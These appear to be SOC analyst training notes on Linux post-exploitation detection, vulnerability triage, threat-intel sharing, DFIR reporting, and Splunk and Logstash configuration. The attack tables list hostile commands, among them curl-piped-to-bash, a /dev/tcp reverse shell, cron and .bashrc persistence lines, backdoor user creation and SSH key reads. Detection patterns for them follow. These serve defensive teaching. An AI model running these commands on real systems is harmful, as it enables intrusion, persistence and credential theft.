✅ Best detection approach: auditd + process tree analysis
✅ No custom malware needed — attackers live off the land

---

### Hack and Forget Attacks
**Characteristics:**
- Fully automated — no human operator after initial compromise
- Performed at massive scale by botnets
- Follow predictable scripted patterns
- Goal is usually: crypto mining, botnet expansion, data theft
- Move on quickly — hundreds of targets per hour

**Common Hack and Forget Attack Flow:**
Botnet scans internet for port 22 (SSH)
↓
Automated credential stuffing/brute force
↓
Successful login (Initial Access)
↓ (automated script executes)
Recon commands: whoami, uname -a, id
↓
Download malware: wget/curl from C2 server
↓
Execute payload: chmod +x, ./payload
↓
Establish persistence: crontab, ~/.bashrc
↓
Move to next target — fully automated

---

### Living off the Land — Linux Attack Commands

**Every attack stage uses prebuilt Linux commands:**

#### Discovery Stage
| Command | Purpose | MITRE Technique |
|---------|---------|----------------|
| `whoami` | Current user | T1033 |
| `id` | User ID and groups | T1033 |
| `uname -a` | OS and kernel version | T1082 |
| `cat /etc/os-release` | Linux distribution info | T1082 |
| `hostname` | Machine hostname | T1082 |
| `ip a` or `ifconfig` | Network interfaces | T1016 |
| `netstat -ano` or `ss -tulnp` | Active connections | T1049 |
| `ps aux` | Running processes | T1057 |
| `ls -la /home/` | User home directories | T1083 |
| `cat /etc/passwd` | User accounts | T1087 |
| `cat /etc/shadow` | Password hashes (if root) | T1003 |
| `find / -perm -4000` | SUID files for privesc | T1548 |
| `crontab -l` | Scheduled tasks | T1053 |

#### Download and Execution Stage
| Command | Purpose | Suspicious When |
|---------|---------|----------------|
| `wget URL` | Download file | Downloading from unknown IP |
| `curl URL -o file` | Download file | Piped directly to bash |
| `curl URL \| bash` | Download and execute | Always suspicious |
| `chmod +x file` | Make executable | After download |
| `./payload` | Execute payload | After chmod |
| `python3 -c 'code'` | Execute Python inline | One-liner reverse shell |
| `bash -i >& /dev/tcp/IP/PORT 0>&1` | Reverse shell | Always suspicious |

#### Persistence Stage
| Command | Purpose | Suspicious When |
|---------|---------|----------------|
| `crontab -e` | Edit cron jobs | Adding new entry |
| `echo "* * * * * wget..." >> /etc/crontab` | Add cron job | External URL in cron |
| `echo "bash -i..." >> ~/.bashrc` | Persist in bash startup | Shell command in .bashrc |
| `echo "bash -i..." >> ~/.profile` | Persist in profile | Shell command in profile |
| `systemctl enable malware` | Enable service | Unknown service |
| `useradd -m backdoor` | Create backdoor user | Unexpected user creation |

#### Lateral Movement Stage
| Command | Purpose | Suspicious When |
|---------|---------|----------------|
| `ssh user@internal-ip` | SSH to internal host | Unusual source |
| `scp file user@host:/path` | Copy files between hosts | Sensitive file transfer |
| `cat ~/.ssh/known_hosts` | Find previously connected hosts | Recon for pivot targets |
| `cat ~/.ssh/id_rsa` | Steal private SSH key | Credential theft |

---

### auditd Detection of Malicious Commands

**auditd captures every command execution via EXECVE syscall.**
This is the most reliable detection method for Linux attacks.

**Key auditd rules for threat detection:**
```bash
# Monitor ALL command execution
auditctl -a always,exit -F arch=b64 -S execve -k commands

# Monitor wget and curl (download cradles)
auditctl -a always,exit -F arch=b64 -S execve \
-F exe=/usr/bin/wget -k suspicious_download
auditctl -a always,exit -F arch=b64 -S execve \
-F exe=/usr/bin/curl -k suspicious_download

# Monitor crontab modifications
auditctl -w /etc/crontab -p wa -k cron_modification
auditctl -w /var/spool/cron -p wa -k cron_modification

# Monitor passwd and shadow (credential access)
auditctl -w /etc/passwd -p rwa -k passwd_access
auditctl -w /etc/shadow -p rwa -k shadow_access

# Monitor SSH known_hosts (lateral movement recon)
auditctl -w /root/.ssh -p rwa -k ssh_recon

# Monitor bash startup files (persistence)
auditctl -w /root/.bashrc -p wa -k bashrc_modification
auditctl -w /root/.profile -p wa -k profile_modification
```

**auditd search commands:**
```bash
# Find all wget/curl executions
ausearch -x wget
ausearch -x curl

# Find reverse shell indicators
ausearch -m EXECVE | grep -E "bash.*tcp|nc.*-e|python.*socket"

# Find crontab modifications
ausearch -k cron_modification

# Find /etc/passwd access
ausearch -k passwd_access

# Find all commands run by specific user
ausearch -ua www-data

# Find recent suspicious downloads
ausearch -x wget --start recent
ausearch -x curl --start recent

# Generate execution report
aureport --exec --start recent
```

---

### Process Tree Analysis for Post-Exploitation

**Suspicious process trees by attack stage:**

| Stage | Suspicious Chain | What it Indicates |
|-------|-----------------|------------------|
| **Initial Access** | sshd → bash → id/whoami | SSH compromise, recon starting |
| **Download** | bash → wget → chmod → ./payload | Malware download and execution |
| **Reverse Shell** | apache2 → bash -i | Web shell RCE |
| **Persistence** | bash → crontab -e | Cron persistence |
| **Lateral Movement** | bash → ssh internal-ip | Pivoting to internal host |
| **Crypto Mining** | bash → ./xmrig | Crypto miner deployment |
| **Hack and Forget** | sshd → bash → wget → chmod → ./miner | Full automated attack chain |

---

### Common Hack and Forget Payload Indicators
```bash
# Crypto miner processes to watch for
ps aux | grep -E "xmrig|minerd|cryptonight|stratum"

# Suspicious processes with high CPU (crypto mining)
top    # Look for unknown processes at 100% CPU

# Unusual network connections (C2 or mining pool)
ss -tulnp | grep -v "expected_services"
netstat -ano | grep ESTABLISHED

# Files dropped in temp directories
ls -la /tmp/
ls -la /var/tmp/
ls -la /dev/shm/

# Recently created executable files
find /tmp /var/tmp /dev/shm -type f -newer /etc/passwd 2>/dev/null
find / -name "*.sh" -newer /etc/passwd -not -path "/proc/*" 2>/dev/null
```

---

### Splunk Searches for Linux Post-Exploitation
```spl
# Detect wget/curl download cradles
index=linux source="/var/log/audit/audit.log"
(type=EXECVE a0="wget" OR a0="curl")
| table _time, host, uid, a0, a1, a2

# Detect reverse shell indicators
index=linux source="/var/log/audit/audit.log" type=EXECVE
(a1="*bash*-i*" OR a2="*/dev/tcp/*" OR a1="*nc*-e*")
| table _time, host, uid, a0, a1, a2

# Detect crontab modification
index=linux source="/var/log/audit/audit.log"
key=cron_modification
| table _time, host, uid, name

# Detect /etc/shadow access (credential theft)
index=linux source="/var/log/audit/audit.log"
key=shadow_access
| table _time, host, uid, name, success

# Detect high frequency command execution (automated attack)
index=linux source="/var/log/audit/audit.log" type=EXECVE
| stats count by host, uid
| where count > 100
| sort -count
```

---

### Linux Post-Exploitation SOC Checklist
✅ Alert on wget/curl downloading from external IPs
✅ Alert on curl URL piped to bash (always malicious)
✅ Alert on chmod +x after download
✅ Monitor /tmp, /var/tmp, /dev/shm for new executables
✅ Alert on bash -i or /dev/tcp reverse shell patterns
✅ Monitor crontab for new entries with external URLs
✅ Alert on ~/.bashrc or ~/.profile modifications
✅ Watch for new user accounts created (useradd)
✅ Monitor for high CPU processes (crypto mining)
✅ Check auditd for /etc/shadow access (credential theft)
✅ Alert on SSH to internal IPs from compromised host
✅ Alert on cat ~/.ssh/id_rsa (SSH key theft)
✅ Correlate all activity with the initial auth.log event
## Vulnerability Notification Triage

### Why This Matters for SOC L1
A SOC queue contains almost as many **vulnerability notifications**
as malware alerts. As an L1 analyst you must know how to identify,
prioritize and organize these alongside active threat alerts.

---

### Vulnerability Intelligence Chain
| Component | Role | Example |
|-----------|------|---------|
| **CVE** | Unique identifier for a vulnerability | CVE-2023-4863 |
| **CVSS** | Severity score for the vulnerability | 8.8 (High) |
| **NVD** | Central database linking CVE to CVSS, exploits and affected products | nvd.nist.gov |
A vulnerability is discovered
↓
Assigned a CVE number (catalogue identifier)
↓
Scored using CVSS (0-10 severity scale)
↓
Published in NVD with full details, exploits and affected products

---

### CVSS Score to Severity (Refresher)
| CVSS Score Range | Severity Level |
|-------------------|---------------|
| 0.0 - 3.9 | Low |
| 4.0 - 6.9 | Medium |
| 7.0 - 8.9 | High |
| 9.0 - 10.0 | Critical |

---

### Vulnerability Notification Triage Workflow
1. Receive vulnerability notification in SOC queue
   ↓
2. Identify the CVE number referenced
   ↓
3. Look up CVE in NVD — check CVSS score and details
   ↓
4. Check if the affected product/version exists in your environment
   ↓
5. Check for known public exploits (Exploit-DB, Metasploit)
   ↓
6. Prioritize by severity (Critical first) AND exploitability
   ↓
7. Escalate to patching/engineering team if applicable
   ↓
8. Document and close if not applicable to the environment

---

### Vulnerability vs Malware Alert — Triage Differences
| | Vulnerability Notification | Malware Alert |
|---|---|---|
| **Nature** | Potential weakness, not yet exploited | Active or attempted compromise |
| **Urgency** | Based on CVSS + exploitability | Based on confirmed activity |
| **Action** | Patch management, risk assessment | Immediate containment and response |
| **Source** | NVD, vendor advisories, scanners | SIEM, EDR, IDS alerts |

---

## Threat Intelligence Sharing — STIX and TAXII

### STIX — The Data Format
STIX is the structured JSON schema used to describe threat
intelligence in a standardized, machine-readable format. It
captures indicators, tactics, techniques, threat actors and
relationships between them.

### TAXII — The Transport Protocol
TAXII is a set of secure APIs used to exchange STIX threat
intelligence in near real-time between organizations.

| Model | Description |
|-------|-------------|
| **Collection** | Threat intel is collected and hosted by a producer; consumers pull data from it |
| **Channel** | Threat intel is published to subscribers from a central server (push model) |

### STIX vs TAXII
| | STIX | TAXII |
|---|---|---|
| **What it is** | The data format | The transport protocol |
| **Analogy** | The letter | The postal service |
| **Content** | Indicators, TTPs, threat actors | API for exchanging STIX data |
STIX (data format) + TAXII (transport) = Automated threat
intelligence sharing between organizations in near real-time

---

### Threat Intelligence Platforms Using STIX/TAXII
| Platform | Description |
|----------|-------------|
| **MISP** | Open source threat intelligence sharing platform |
| **AlienVault OTX** | Open Threat Exchange, community threat intel |
| **Anomali** | Commercial threat intelligence platform |
| **IBM X-Force Exchange** | Commercial threat intel sharing |

---

### Vulnerability and Threat Intel SOC Checklist
✅ Check CVSS score before prioritizing a vulnerability notification
✅ Verify if the affected product exists in your environment
✅ Check NVD for known public exploits (increases urgency)
✅ Escalate Critical/High CVSS vulnerabilities immediately
✅ Subscribe to TAXII feeds for real-time threat intelligence
✅ Use STIX-formatted intel to enrich SIEM detection rules
✅ Cross-reference IOCs from threat intel against your logs
✅ Document vulnerability triage decisions for audit trail
## Report Writing for SOC L2

### Audience-Specific Reporting
Different audiences need different reports from the same incident:

| Audience | Focus | Style |
|----------|-------|-------|
| **C-level leadership** | Business impact, risk, cost | Non-technical, executive summary |
| **MSSP customers** | What happened, what was done | Clear, professional, moderate detail |
| **DFIR team members** | Raw facts and evidence | Technical, dense, no filler |

**Key principle:** DFIR teams care less about style and language
and more about raw facts. **One page of real SIEM findings is
worth more than ten pages of filler text.**

---

### DFIR Handover Notes — Required Sections

| Section | What to Include |
|---------|-----------------|
| **Incident Context** | How everything started, what log sources the SOC monitors |
| **Attack Timeline** | When and where the attack started, step-by-step progression |
| **Attack Scope** | All affected hosts, users and related assets |
| **Performed Actions** | What response actions have already been taken (by SOC or customer) |
| **Raw Indicators** | IPs, domains, hashes, scripts, tools and other IOCs identified |

---

### DFIR Handover Notes Template
Incident Handover Notes — [Incident ID]
Incident Context
• Detection source: [SIEM/EDR alert name]
• Monitored log sources: [auth.log, Sysmon, firewall, etc]
• Initial trigger: [what alerted the SOC]
Attack Timeline
Timestamp	Event	Source
2026-12-02 09:14	Initial Access via RDP brute force	auth.log
2026-12-02 09:17	Discovery commands executed	Sysmon Event 1
2026-12-02 09:22	Payload downloaded from C2	Sysmon Event 3
Attack Scope
Performed Actions
• Affected hosts: [hostname, IP]
• Affected users: [username, role]
• Affected systems/data: [databases, file shares, etc]
Performed Actions
- Host isolated via EDR
- Compromised credentials reset
- Firewall rule added to block C2 IP
- Logs preserved for forensics
Raw Indicators (IOCs)
Type	Value
IP	185.220.101.45
Domain	malicious-c2.com
SHA256	a1b2c3d4e5f6...
File	payload.exe

---

### Why "One Page Beats Ten Pages of Filler"
❌ Bad DFIR handover:
"The team noticed some unusual activity on the network that
appeared concerning. After investigating for some time, we
believe there may have been unauthorized access, though the
full scope is still being determined..."

✅ Good DFIR handover:
Initial Access: RDP brute force from 185.220.101.45 at 09:14
Discovery: whoami, systeminfo, net user executed at 09:17
C2: Beaconing to malicious-c2.com:443 every 60s starting 09:22
Affected host: WKSTN-042 (10.0.5.112), user: jsmith

The second version gives the DFIR team everything they need to
continue the investigation immediately — no interpretation needed.

---

### Responsible AI Usage in Report Writing

**Where GenAI helps:**
| Use Case | Benefit |
|----------|---------|
| **Summarizing incidents** | Condenses raw technical findings into readable summaries |
| **Adapting style for audience** | Rewrites the same facts for executives vs technical teams |
| **Drafting initial reports** | Speeds up report writing from raw notes |

**Responsible usage principles:**
✅ AI should summarize YOUR findings, not invent new ones
✅ Always verify AI-generated content against raw evidence
✅ Never paste sensitive data (IPs, credentials) into public AI tools
without organizational approval
✅ Use AI for style/clarity, not for technical accuracy claims
✅ Human analyst remains responsible for final report accuracy
✅ Check organizational policy on AI tool usage before using it
with incident data

---

### Report Writing SOC Checklist
✅ Identify the audience before writing (C-level, customer, DFIR)
✅ For DFIR reports: facts and evidence over narrative style
✅ Include incident context, timeline, scope, actions and IOCs
✅ Use tables and structured format — not prose paragraphs
✅ Timestamp every event in the timeline
✅ List all IOCs in a structured, copy-paste ready format
✅ Document what has already been done to avoid duplicate work
✅ If using GenAI, verify all technical details against raw evidence
✅ Never include sensitive incident data in public AI tools
## Splunk Data Manipulation and Configuration

### Splunk Configuration Files Overview
| Config File | Purpose |
|-------------|---------|
| **inputs.conf** | Defines what data Splunk ingests and from where |
| **props.conf** | Defines parsing rules for specific source types |
| **transforms.conf** | Defines data transformations and enrichments |
| **outputs.conf** | Defines where indexed data is forwarded to |

### How They Work Together
inputs.conf
    ↓ (defines WHAT to collect and FROM WHERE)
props.conf
    ↓ (defines HOW to parse the raw data into events)
transforms.conf
    ↓ (defines additional transformations/enrichments)
outputs.conf
    ↓ (defines WHERE processed data is sent, if forwarding)
Indexed and searchable in Splunk

---

### Splunk Configuration Directory Structure
| Location | Purpose | Edit Here? |
|----------|---------|-----------|
| `/opt/splunk/etc/system/default` | Default configuration files shipped with Splunk | ❌ Never — overwritten on updates |
| `/opt/splunk/etc/system/local` | Custom configuration overrides | ✅ Yes — takes priority over default |

**Golden rule:**
✅ ALWAYS make custom changes in /opt/splunk/etc/system/local
❌ NEVER edit files in /opt/splunk/etc/system/default
   (they get overwritten on every Splunk update)

Splunk config layering: local overrides default

---

### inputs.conf — Example
```ini
# /opt/splunk/etc/system/local/inputs.conf

[monitor:///var/log/auth.log]
sourcetype = linux_auth
index = main

[monitor:///var/log/vpn/]
sourcetype = vpn_logs
index = main
```

### props.conf — Example
```ini
# /opt/splunk/etc/system/local/props.conf

[vpn_logs]
TIME_FORMAT = %Y-%m-%d %H:%M:%S
LINE_BREAKER = ([\r\n]+)
SHOULD_LINEMERGE = false
```

### transforms.conf — Example
```ini
# /opt/splunk/etc/system/local/transforms.conf

[mask_credit_cards]
REGEX = \d{4}-\d{4}-\d{4}-(\d{4})
FORMAT = XXXX-XXXX-XXXX-$1
DEST_KEY = _raw
```

### outputs.conf — Example
```ini
# /opt/splunk/etc/system/local/outputs.conf

[tcpout]
defaultGroup = remote_indexers

[tcpout:remote_indexers]
server = 10.0.1.50:9997
```

---

### Searching Ingested Data
Once data is ingested via inputs.conf, search it with:
```spl
index=main sourcetype=vpn_logs
```

**More examples using the same pattern:**
```spl
# View all VPN logs
index=main sourcetype=vpn_logs

# View auth logs
index=main sourcetype=linux_auth

# Count events by sourcetype (verify ingestion worked)
index=main | stats count by sourcetype

# Check for parsing errors after config changes
index=_internal sourcetype=splunkd log_level=ERROR
```

---

### Splunk Config Troubleshooting Workflow
1. Make config change in /opt/splunk/etc/system/local/
2. Restart Splunk: splunk restart
3. Check for ingestion: index=main | stats count by sourcetype
4. Check for errors: index=_internal sourcetype=splunkd log_level=ERROR
5. Verify event parsing with: index=main sourcetype=<your_sourcetype>
6. If events are not breaking correctly — check LINE_BREAKER in props.conf
7. If timestamps are wrong — check TIME_FORMAT in props.conf

---

### Splunk Data Manipulation Checklist
✅ Never edit files in /opt/splunk/etc/system/default
✅ Always create/edit configs in /opt/splunk/etc/system/local
✅ Use inputs.conf to define new data sources
✅ Use props.conf to fix parsing issues (timestamps, line breaking)
✅ Use transforms.conf for field extraction or data masking
✅ Use outputs.conf only when forwarding to another Splunk instance
✅ Restart Splunk after any config file changes
✅ Verify ingestion with index=_internal error checks
✅ Test searches against new sourcetype before building dashboards
## Splunk Event Line Breaking — BREAK_ONLY_BEFORE

### The Problem It Solves
Some log files contain multi-line events (stack traces, multi-line
network logs, application logs with wrapped text). Without proper
configuration, Splunk may incorrectly break these into multiple
separate events instead of treating them as one.

### BREAK_ONLY_BEFORE vs LINE_BREAKER
| Setting | Behavior |
|---------|----------|
| **LINE_BREAKER** | Breaks events at every match of the regex (default behavior) |
| **BREAK_ONLY_BEFORE** | Only starts a NEW event when the regex matches; everything else merges into the current event until the next match |
Example multi-line log:
[Network-log]: Connection established 10.0.0.5:443
Status: Success
Bytes sent: 4096
Bytes received: 8192
[Network-log]: Connection established 10.0.0.6:80
Status: Failed

With `BREAK_ONLY_BEFORE = ^\[Network-log\]:`, Splunk treats each
block starting with `[Network-log]:` as ONE complete event,
including all the following lines (Status, Bytes sent, etc)
until the next `[Network-log]:` line appears.

---

### props.conf Example — BREAK_ONLY_BEFORE
```ini
# /opt/splunk/etc/system/local/props.conf

[network_logs]
BREAK_ONLY_BEFORE = ^\[Network-log\]:
SHOULD_LINEMERGE = true
TIME_FORMAT = %Y-%m-%d %H:%M:%S
```

### Regex Breakdown
| Part | Meaning |
|------|---------|
| `^` | Start of the line |
| `\[` | Literal opening square bracket (escaped) |
| `Network-log` | Literal text to match |
| `\]` | Literal closing square bracket (escaped) |
| `:` | Literal colon |

**Result:** Only lines starting with `[Network-log]:` trigger a
new event boundary — everything else is merged into that event.

---

### Related props.conf Line Breaking Settings
| Setting | Purpose |
|---------|---------|
| `LINE_BREAKER` | Regex defining where to break events (most common method) |
| `BREAK_ONLY_BEFORE` | Only break before matching lines (for multi-line events) |
| `BREAK_ONLY_BEFORE_DATE` | Only break before a recognized date/timestamp |
| `SHOULD_LINEMERGE` | Whether to merge multiple lines into one event (true/false) |
| `MAX_EVENTS` | Maximum number of lines allowed in a single event |

---

### Testing Event Breaking in Splunk
```spl
# After configuring BREAK_ONLY_BEFORE, verify correct event breaking
index=main sourcetype=network_logs
| head 5

# Check event count — should match expected number of logical events,
# not the raw line count
index=main sourcetype=network_logs | stats count

# If events are breaking incorrectly, check for parsing errors
index=_internal sourcetype=splunkd log_level=ERROR source=*network_logs*
```

---

### Splunk Line Breaking Troubleshooting Checklist
✅ Identify the unique pattern that marks the START of each event
✅ Use BREAK_ONLY_BEFORE for multi-line events (stack traces,
   network logs, structured multi-line records)
✅ Use LINE_BREAKER for simple single-line-per-event logs
✅ Escape special regex characters like [ ] ( ) . in the pattern
✅ Test with a small sample before applying to production data
✅ Verify event count makes logical sense after the change
✅ Restart Splunk after modifying props.conf
## Elastic Stack — Logstash

### What is Logstash?
Logstash is the data processing component of the Elastic Stack
(ELK — Elasticsearch, Logstash, Kibana). It ingests data from
multiple sources, transforms it through filters, and sends it
to a destination (typically Elasticsearch).
Input → Filter → Output
(collect) (transform) (send)

---

### Logstash Pipeline Structure
Every Logstash configuration follows the same three-stage pattern:
input {

Where the data comes from

}

filter {

How the data is transformed/enriched

}

output {

Where the data is sent

}

---

### Logstash Input Plugins
| Plugin | Purpose | Required Settings |
|--------|---------|-------------------|
| **file** | Monitor and ingest a local log file (ex: Linux syslog) | path |
| **beats** | Receive data from Filebeat/Winlogbeat agents | port |
| **tcp/udp** | Receive data over network sockets | port |
| **google_cloud_storage** | Ingest data from GCS buckets | bucket_id |
| **syslog** | Receive syslog messages over network | port, protocol |

**Example — file input (Linux syslog):**
```ruby
input {
  file {
    path => "/var/log/syslog"
    start_position => "beginning"
    sincedb_path => "/dev/null"
  }
}
```

**Example — Google Cloud Storage input:**
```ruby
input {
  google_cloud_storage {
    bucket_id => "my-log-bucket"
    interval => 60
  }
}
```

---

### Logstash Filter Plugins
| Plugin | Purpose |
|--------|---------|
| **mutate** | Rename, replace and modify event fields |
| **prune** | Remove unwanted fields from events |
| **grok** | Parse unstructured text into structured fields using patterns |
| **date** | Parse and set the correct timestamp field |
| **geoip** | Enrich events with geographic location from an IP address |
| **json** | Parse JSON formatted log data |

**Example — mutate filter:**
```ruby
filter {
  mutate {
    rename => { "src" => "source_ip" }
    replace => { "severity" => "high" }
    remove_field => [ "unwanted_field" ]
  }
}
```

**Example — prune filter:**
```ruby
filter {
  prune {
    whitelist_names => [ "timestamp", "source_ip", "message", "severity" ]
  }
}
```

**Example — grok filter (parsing syslog):**
```ruby
filter {
  grok {
    match => { "message" => "%{SYSLOGTIMESTAMP:timestamp} %{SYSLOGHOST:hostname} %{DATA:program}: %{GREEDYDATA:log_message}" }
  }
}
```

---

### Logstash Output Plugins
| Plugin | Purpose | Required Settings |
|--------|---------|-------------------|
| **stdout** | Print events to the console (debugging) | codec (optional) |
| **elasticsearch** | Send processed data to Elasticsearch | hosts, index |
| **syslog** | Forward events to a remote syslog server | host, port, protocol |
| **file** | Write events to a local file | path |

**Example — stdout output (for testing/debugging):**
```ruby
output {
  stdout {
    codec => rubydebug
  }
}
```

**Example — syslog output block:**
```ruby
output {
  syslog {
    host => "10.0.1.50"
    port => 514
    protocol => "udp"
  }
}
```

**Example — elasticsearch output:**
```ruby
output {
  elasticsearch {
    hosts => ["localhost:9200"]
    index => "syslog-%{+YYYY.MM.dd}"
  }
}
```

---

### Complete Logstash Pipeline Example
```ruby
input {
  file {
    path => "/var/log/syslog"
    start_position => "beginning"
  }
}

filter {
  grok {
    match => { "message" => "%{SYSLOGTIMESTAMP:timestamp} %{SYSLOGHOST:hostname} %{DATA:program}: %{GREEDYDATA:log_message}" }
  }
  mutate {
    rename => { "hostname" => "host_name" }
  }
  prune {
    whitelist_names => [ "timestamp", "host_name", "program", "log_message" ]
  }
}

output {
  stdout {
    codec => rubydebug
  }
  elasticsearch {
    hosts => ["localhost:9200"]
    index => "syslog-%{+YYYY.MM.dd}"
  }
}
```

---

### Logstash vs Splunk — Quick Comparison
| | Logstash (Elastic Stack) | Splunk |
|---|---|---|
| **Pipeline stages** | input / filter / output | inputs.conf / props.conf+transforms.conf / outputs.conf |
| **Config format** | Ruby-style blocks (.conf) | INI-style stanzas (.conf) |
| **Parsing language** | grok patterns | regex (LINE_BREAKER, etc) |
| **Field renaming** | mutate filter | EXTRACT / eval in search |
| **Field removal** | prune filter | fields.conf or search-time filtering |
| **Cost model** | Free, open source | Licensed (volume-based) |

---

### Logstash Testing and Troubleshooting
```bash
# Test a Logstash config file for syntax errors
bin/logstash --config.test_and_exit -f /etc/logstash/conf.d/syslog.conf

# Run Logstash with a specific config file
bin/logstash -f /etc/logstash/conf.d/syslog.conf

# Run Logstash with stdin input for quick testing
bin/logstash -e 'input { stdin {} } output { stdout {} }'

# Check Logstash logs for errors
tail -f /var/log/logstash/logstash-plain.log
```

---

### Logstash SOC Lab Checklist
✅ Define input source (file, beats, syslog, etc)
✅ Use grok to parse unstructured log formats
✅ Use mutate to rename fields for consistency
✅ Use prune to remove unnecessary/noisy fields
✅ Use date filter to ensure correct event timestamps
✅ Test with stdout output before sending to Elasticsearch
✅ Validate config syntax with --config.test_and_exit
✅ Monitor logstash-plain.log for pipeline errors
✅ Use geoip filter to enrich IP addresses with location data
